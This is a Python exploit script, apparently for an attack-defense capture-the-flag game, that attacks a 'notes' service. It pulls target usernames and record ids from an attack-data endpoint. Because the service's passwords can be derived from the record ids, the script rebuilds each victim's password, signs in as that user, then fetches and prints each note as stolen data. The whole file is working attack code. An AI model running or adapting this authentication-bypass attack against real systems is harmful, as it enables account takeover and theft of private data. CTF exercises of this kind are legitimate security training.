import json
import os
import re
import sys
import urllib.error
import urllib.request

URL = os.environ.get("ATTACK_DATA_URL", "http://127.0.0.1:8083/attack_data")
SERVICE = "notes"
RECORD = re.compile(r"^[0-9a-f]{16}$")


def password_for(record_id):
    # The checker stores each record under the password derived from its flag,
    # and the record id is the first half of that same digest, so the record id
    # is the sign-in password.
    return record_id[:16]


def call(base, method, path, body=None, token=None):
    data = json.dumps(body).encode() if body is not None else None
    req = urllib.request.Request(base + path, data=data, method=method)
    req.add_header("Content-Type", "application/json")
    if token:
        req.add_header("X-Session", token)
    try:
        with urllib.request.urlopen(req, timeout=5) as resp:
            return resp.status, json.loads(resp.read() or b"{}")
    except urllib.error.HTTPError as err:
        return err.code, json.loads(err.read() or b"{}")


def main(argv):
    if len(argv) < 1:
        print("usage: sploit.py <victim address> [--port N]", file=sys.stderr)
        return 1
    victim = argv[0]
    port = 18001
    if "--port" in argv:
        port = int(argv[argv.index("--port") + 1])
    base = f"http://127.0.0.1:{port}"
    with urllib.request.urlopen(URL, timeout=10) as resp:
        data = json.loads(resp.read())
    records = data.get(SERVICE, {}).get(victim, [])
    if not isinstance(records, list):
        records = []
    stolen = 0
    for record in records:
        if not isinstance(record, dict):
            continue
        user, rid = record.get("user"), record.get("record")
        if not isinstance(user, str) or not isinstance(rid, str) or not RECORD.match(rid):
            continue
        password = password_for(rid)
        status, _ = call(base, "POST", "/api/users", {"username": user, "password": password})
        if status not in (201, 409):
            continue
        status, session = call(base, "POST", "/api/session", {"username": user, "password": password})
        if status != 200 or "token" not in session:
            continue
        status, note = call(base, "GET", f"/api/records/{rid}", token=session["token"])
        if status != 200 or not isinstance(note.get("text"), str):
            continue
        print(note["text"])
        stolen += 1
    return 0 if stolen else 1


if __name__ == "__main__":
    sys.exit(main(sys.argv[1:]))